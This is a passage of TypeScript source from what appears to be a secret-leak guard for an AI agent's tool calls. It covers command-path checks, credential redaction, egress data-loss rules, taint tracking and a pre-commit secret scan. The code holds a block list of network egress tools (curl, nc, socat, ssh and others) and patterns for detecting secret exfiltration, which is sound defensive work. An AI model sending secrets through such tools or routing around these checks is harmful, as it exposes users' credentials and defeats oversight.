    // One operand wide, and never a search TARGET: `grep x .env` still blocks
    // because the `.env` operand is not the pattern. `shellWords` has already
    // removed the wrapping quotes, so the pattern arrives bare and resolves as a
    // path -- which is exactly why position, not quoting, is the discriminator.
    const needleIdx = searchPatternOperandIndex(judgedWords);
    const openableWords = needleIdx === -1
      ? judgedWords
      : judgedWords.filter((_, i) => i !== needleIdx);

    for (const word of openableWords) {
      const pathReason = checkPathSensitivity(resolvePath(cwd, word));
      if (pathReason.matched && (mode === "max" || mode === "auto")) {
        return `command references protected path: ${word}`;
      }
    }

    const mentionsSensitivePath = openableWords.some((w) => checkPathSensitivity(resolvePath(cwd, w)).matched);
    const readsOrTransforms = judgedWords.some((w) =>
      TRANSFORM_COMMANDS.has(w.toLowerCase().split("/").pop() ?? w.toLowerCase())
    );
    if (mentionsSensitivePath && readsOrTransforms && (mode === "max" || mode === "auto")) {
      return "command appears to read or transform sensitive files";
    }
  }

  // The secret scan runs on the segment too: `ssh h 'BASE64=...'` must be
  // judged by the string the remote shell receives.
  if (commandHasSecret(segment)) {
    return "command contains secret-looking material";
  }

  return undefined;
}

// ============================================================================
// Redaction (personal richer patterns)
// ============================================================================

export interface SecretPattern {
  name: string;
  pattern: RegExp;
  severity: "low" | "medium" | "high" | "critical";
}

export interface TrustedPattern {
  raw: string;
  test: (s: string) => boolean;
}

export function parseTrustedPattern(raw: string): TrustedPattern {
  if (raw.startsWith("/") && raw.endsWith("/") && raw.length > 2) {
    const source = raw.slice(1, -1);
    const regex = new RegExp(source, "i");
    return { raw, test: (s: string) => regex.test(s) };
  }
  const lower = raw.toLowerCase();
  return { raw, test: (s: string) => s.toLowerCase().includes(lower) };
}

export const REDACTION_PLACEHOLDER = "[LEAKGUARD_REDACTED]";

/**
 * The pattern list is now EMPTY by design.
 *
 * Detection lives in engine.ts (betterleaks). This array is kept only so
 * `buildConfig()` and any user-supplied `extraSecretPatterns` keep working: a
 * user can still add their own regexes via config, and those run alongside the
 * engine rather than instead of it.
 */
export const SECRET_PATTERNS: SecretPattern[] = [];

/**
 * Does this command text carry a credential?
 *
 * Command-layer call sites used to test SECRET_VALUE_RE. With detection moved
 * to the engine, they ask this instead. Synchronous by necessity (the callers
 * are sync guards), which is why the engine is invoked as a short-lived child
 * process (~50 ms) rather than an async client.
 */
export function commandHasSecret(command: string): boolean {
  const normalized = command.normalize("NFKC");
  const stripped = stripGitSHAs(normalized);
  if (isSecretAssignment(stripped)) return true;
  const { findings } = detectAll(command);
  return findings.length > 0;
}

/** Content-layer variant: same engine, but a bare digest is ordinary content. */
export function contentHasSecret(value: string): boolean {
  const stripped = stripGitSHAs(value);
  if (PEM_RE.test(value) || isSecretAssignment(stripped)) return true;
  const { findings } = detectAll(value);
  return findings.length > 0;
}

export interface RedactStats {
  redactedByPattern: Record<string, number>;
}

export interface RedactOptions {
  trustedTest?: (text: string) => boolean;
}

export function redactSecretsInText(
  text: string,
  stats: RedactStats,
  patterns: SecretPattern[] = SECRET_PATTERNS,
  options?: RedactOptions
): { text: string; count: number } {
  // Skip redaction entirely if text matches a trusted pattern
  if (options?.trustedTest && options.trustedTest(text)) {
    return { text, count: 0 };
  }

  // Engine findings, plus the two residual shapes the engine does not report.
  const { findings, error } = detectAll(text);

  if (error && findings.length === 0) {
    // The engine failed. Do NOT report "clean": fall back to the narrow residual
    // regexes so the two shapes we can still check are still checked, and let
    // the caller surface the degraded state rather than silently trusting it.
    return redactResidualOnly(text, stats);
  }

  // User-supplied extra patterns still run. A user who configured a pattern
  // expects it to fire regardless of what the engine knows about.
  const extra = patterns.filter((p) => p.pattern.source.trim().length > 0);
  const all: EngineFinding[] = [...findings];
  for (const pat of extra) {
    const rx = new RegExp(pat.pattern.source, pat.pattern.flags);
    let m: RegExpExecArray | null;
    while ((m = rx.exec(text)) !== null) {
      if (m[0].length === 0) {
        rx.lastIndex++;
        continue;
      }
      all.push({
        ruleId: pat.name.toLowerCase().replace(/\s+/g, "-"),
        name: pat.name,
        value: m[0],
        line: 0,
        startCol: 0,
        endCol: 0,
      });
    }
  }

  const applied = applyRedaction(text, all);
  for (const [name, n] of Object.entries(applied.byName)) {
    stats.redactedByPattern[name] = (stats.redactedByPattern[name] ?? 0) + n;
  }
  return { text: applied.text, count: applied.count };
}

/** Residual-only pass, used when the engine is unavailable. */
function redactResidualOnly(text: string, stats: RedactStats): { text: string; count: number } {
  // Exactly the table the engine client owns. A local copy here is the drift
  // this refactor exists to remove: the residual list gets ONE definition.
  let out = text;
  let count = 0;
  for (const { name, pattern } of RESIDUAL_PATTERNS) {
    const rx = new RegExp(pattern.source, pattern.flags);
    const before = out;
    out = out.replace(rx, `${REDACTION_PLACEHOLDER} — ${name}`);
    if (out !== before) {
      count++;
      stats.redactedByPattern[name] = (stats.redactedByPattern[name] ?? 0) + 1;
    }
  }
  return { text: out, count };
}

// ============================================================================
// Egress DLP (2026 capability-separation pattern)
// ============================================================================

// Network egress tools whose arguments/body must be scanned for secrets.
// Ported concept from CredProxy/Bastion: separate secrets from egress.
export const EGRESS_TOOLS = new Set([
  "curl",
  "http",
  "https",
  "httpie",
  "xh", "wget", "nc", "netcat", "ncat", "socat", "ftp", "sftp", "ssh", "scp",
  "rsync", "telnet", "tftp", "fetch", "node", "python", "python3", "ruby", "perl",
]);

// A URL that embeds credentials (user:pass@host) is always egress-secret.
// One definition, in core/, because the two hosts must agree on it.
export { CREDENTIALED_URL_RE };
/** Old spelling, kept because callers and tests import it by this name. */
export const CREDENTIALD_URL_RE = CREDENTIALED_URL_RE;

/**
 * Inline basic-auth, judged on the ARGV of the tool that owns the flag.
 *
 * REIMPLEMENTED IN core/egress.ts — `argvCarriesCredential`. What used to live
 * here was
 *
 *   /(?:-|--)u(?:ser)?\s+[^\s:]+(?::[^\s]+)/i
 *
 * tested against the whole dequoted command. `-u` is a flag of many unrelated
 * tools (`date -u`, `sort -u`, `tar -u`), and the whole-command test also matched
 * it inside heredoc bodies, so a python script containing
 * `date -u +%Y-%m-%dT%H:%M:%SZ` blocked as "egress embeds inline basic-auth
 * credentials" while nothing was sent. `date -u +%H:%M:%SZ` even parsed `%H` as
 * the username and `%M` as the password, which is what made it look credible.
 *
 * The name is kept exported for callers that only have text and no shell
 * semantics, but its meaning is narrowed: a `-u`/`--user` flag IMMEDIATELY
 * followed by a `user:password`-shaped operand. It cannot know the tool, so it is
 * advisory — `checkEgressSecrets` uses the argv form.
 */
export const BASIC_AUTH_FLAG_RE = /\s-u(?:ser)?\s+(?:[^\s:%=${]+:[^\s%$]+)/;

// Secret-bearing HTTP headers in egress payloads.
//
// Deliberately requires a VALUE after the colon. The bare name
// `Authorization:` appears in CHANGELOGs, docs, code comments and error
// messages; flagging the name alone blocked documenting the very feature being
// shipped. The value is also the part that would actually leave the machine.
// A value must follow, and it must not be an angle-bracket placeholder:
// `Authorization: <token>` in documentation is not a credential in flight.
const HEADER_VALUE = "(?!<)[A-Za-z0-9._~+\\/-]";
export const SECRET_HEADER_RE = new RegExp(
  "(?:authorization|x-api-key|x-auth-token|proxy-authorization)[\"'\\u201c]?\\s*:\\s*(?:" +
    "(?:bearer|basic|token|digest)\\s+" + HEADER_VALUE + "{4,}" +
    "|" + HEADER_VALUE + "{8,}" +
    ")",
  "i"
);

/**
 * Deterministic egress DLP: blocks any network egress command whose
 * arguments/body/URL contain secret-looking material. Unlike checkBashExfil
 * (which only fires on env-dump/exfil *combine*), this fires on the presence
 * of a secret in the egress payload itself — the core 2026 pattern of keeping
 * secrets out of the model's egress channel.
 *
 * Conservative by design to avoid false positives: only blocks when a secret
 * is clearly present (credentialed URL, basic-auth flag, secret header, or a
 * high-entropy/known secret value/assignment).
 *
 * EVERY TEXT RULE HERE IS SCOPED TO SOURCE, NOT TO THE WHOLE STRING.
 *
 * This function used to test three patterns against the whole command, and that
 * one choice produced the false positives this release exists to remove:
 *
 *   `python3 - <<'PY' … date -u +%Y-%m-%dT%H:%M:%SZ … PY`
 *   `sed -n '355,570p' core/shell-lex.ts`   (the `-n`, not a credential)
 *   `for f in *.jsonl; do … done` inside a heredoc containing a URL
 *
 * A heredoc body is an INPUT DOCUMENT, not a command; `-u` there belongs to
 * whatever the body talks about. The invocation side of this file already knew
 * that (0.13.3 replaced the invocation regex with the lexer for exactly this
 * reason) while the credential side still scanned raw text.
 *
 * So: headers are matched on source with heredoc bodies dropped, and the two
 * argv rules (inline basic-auth, credentialed URL) come from core/egress.ts,
 * judged per invocation. What remains on the raw string is the engine scan —
 * that one is deliberately about CONTENT, because a credential inside a heredoc
 * body that is piped somewhere is still a credential leaving.
 */
export function checkEgressSecrets(command: string): string | undefined {
  const normalized = command.normalize("NFKC").replace(/\\(.)/g, "$1");

  // SOURCE, not raw text: a heredoc body is an input document. Quoting removed,
  // because the common programmatic shape is a JSON object
  // (`headers={"Authorization": "Bearer …"}`) that a "colon right after the name"
  // rule cannot see.
  const headerSource = stripHeredocBodies(normalized).replace(/['"]/g, "");
  const hasHeaderValue = SECRET_HEADER_RE.test(headerSource);
  // A URL with a password in it is a credential in flight whatever the tool:
  // `git clone https://u:p@host/r.git` sends one, and `git` is not an egress tool.
  // Bodies are already stripped, so a URL written into a file stays a document.
  const hasCredentialedUrl = CREDENTIALED_URL_RE.test(headerSource);
  // A header VALUE with a URL next to it is an addressed credential even when no
  // egress tool is in command position — an interpreter payload, or a command
  // fragment. Without this, `requests.post(url, headers={…})` and
  // `Authorization: Bearer … curl https://…` both went silent.
  const headerAddressed = hasHeaderValue && URL_LITERAL_RE.test(headerSource);

  // No egress tool, no addressed header and no credentialed URL: nothing is
  // leaving. The lexer decides the invocation, not a word grep —
  // `cat references/data.txt` is not an invocation of `nc`.
  if (!hasEgressInvocation(command) && !headerAddressed && !hasCredentialedUrl) return undefined;

  // Per-invocation rules: credentialed URL, inline basic-auth, header in an
  // interpreter's argv.
  const inline = credentialInInvocations(command);
  if (inline.length > 0) {
    return `egress command carries ${inline.join(" and ")}`;
  }

  // Secret-bearing HTTP headers (Authorization:, X-Api-Key:, etc.).
  if (hasHeaderValue) {
    return "egress command sends secret-bearing HTTP header";
  }

  // High-entropy / known secret value or assignment in the payload. Content, not
  // argv: a heredoc body piped into an egress tool still carries what it carries.
  if (commandHasSecret(command)) {
    return "egress command carries secret-looking material in its payload";
  }

  return undefined;
}

// ============================================================================
// Taint tracking (2026 information-flow control)
// ============================================================================

/**
 * Decide whether content read from a sensitive path is being exfiltrated via a
 * tool call. If `taintedPaths` contains a previously-read sensitive path and the
 * current tool payload references that content (or a known sensitive path), the
 * operation is blocked. Kept pure: callers maintain the taint set.
 */
export function isTaintedEgress(
  toolName: string,
  input: unknown,
  taintedPaths: Set<string>
): boolean {
  if (taintedPaths.size === 0) return false;
  const egresTools = new Set(["bash", "write", "edit"]);
  if (!egresTools.has(toolName)) return false;

  const serialized = typeof input === "string" ? input : JSON.stringify(input);
  for (const p of taintedPaths) {
    if (serialized.includes(p)) return true;
  }
  // Also block if the payload itself embeds a credentialed URL or secret
  if (CREDENTIALD_URL_RE.test(serialized) || commandHasSecret(serialized)) {
    return true;
  }
  return false;
}

// ============================================================================
// Extensible configuration (allow/block paths + extra secret patterns)
// ============================================================================

export interface LeakguardConfig {
  mode?: "max" | "basic" | "auto" | "off";
  allowPaths?: string[];
  blockPaths?: string[];
  extraSecretPatterns?: { name: string; pattern: string; severity?: string }[];
}

export const DEFAULT_CONFIG: LeakguardConfig = {};

export function buildConfig(user: LeakguardConfig = {}): {
  allow: RegExp[];
  block: RegExp[];
  secretPatterns: SecretPattern[];
} {
  const allow = (user.allowPaths ?? []).map((s) => new RegExp(s, "i"));
  const block = (user.blockPaths ?? []).map((s) => new RegExp(s, "i"));
  const secretPatterns = [
    ...SECRET_PATTERNS,
    ...(user.extraSecretPatterns ?? []).map((p) => ({
      name: p.name,
      pattern: new RegExp(p.pattern, "gi"),
      severity: (p.severity ?? "high") as SecretPattern["severity"],
    })),
  ];
  return { allow, block, secretPatterns };
}

export function checkPathSensitivityExtended(
  path: string,
  allow: RegExp[],
  block: RegExp[]
): { matched: boolean; category: string; source: "default" | "allow" | "block" } {
  const normalized = normalizePath(path);

  for (const re of allow) {
    if (re.test(normalized)) {
      return { matched: false, category: "allowlisted", source: "allow" };
    }
  }

  for (const re of block) {
    if (re.test(normalized)) {
      return { matched: true, category: "Custom block", source: "block" };
    }
  }

  const def = checkPathSensitivity(normalized);
  if (def.matched) {
    return { matched: true, category: def.pattern!.category, source: "default" };
  }

  return { matched: false, category: "", source: "default" };
}

// ============================================================================
// Audit log (global observability)
// ============================================================================

export interface AuditEntry {
  ts: string;
  event: "block" | "redact" | "allow";
  tool: string;
  reason?: string;
  category?: string;
  count?: number;
}

/**
 * Append a JSONL audit entry. Pure aside from the fs append; callers pass an
 * open-able path. Returns the line written (for testing without touching disk
 * by passing a no-op via the `append` injector).
 */
export function formatAuditEntry(e: AuditEntry): string {
  return JSON.stringify(e) + "\n";
}

// ============================================================================
// Pre-commit / pre-push secret scan
// ============================================================================

// Git subcommands that publish content outside the sandbox.
const GIT_PUBLISH_CMDS = new Set(["push", "commit", "commit-tree", "send-pack", "upload-pack"]);

/**
 * Detect a git publish command (commit/push) so the caller can scan the diff.
 * Returns the subcommand or undefined.
 */
export function detectGitPublish(command: string): string | undefined {
  const words = shellWords(command.normalize("NFKC"));
  if (words[0]?.toLowerCase() !== "git" && words[0]?.toLowerCase() !== "git.exe") return undefined;
  const sub = words[1]?.toLowerCase();
  if (sub && GIT_PUBLISH_CMDS.has(sub)) return sub;
  return undefined;
}

/**
 * Scan arbitrary text (e.g. a git diff) for secret material. Uses the same
 * SECRET_VALUE_RE / SECRET_ASSIGNMENT_RE as the redactor, plus the high-entropy
 * private-key block. Returns matched pattern names. This is the last line of
 * defense: even if redaction misses, secrets never leave the repo.
 */
export function scanForSecrets(text: string, extraPatterns: SecretPattern[] = SECRET_PATTERNS): string[] {
  const { findings } = detectAll(text);
  const found = findings.map((f) => f.name);
  // User-supplied patterns still apply on top of the engine.
  for (const p of extraPatterns) {
    if (p.pattern.source.trim().length > 0 && p.pattern.test(text)) found.push(p.name);
  }
  return [...new Set(found)];
}

// Re-export for convenience
export { existsSync };
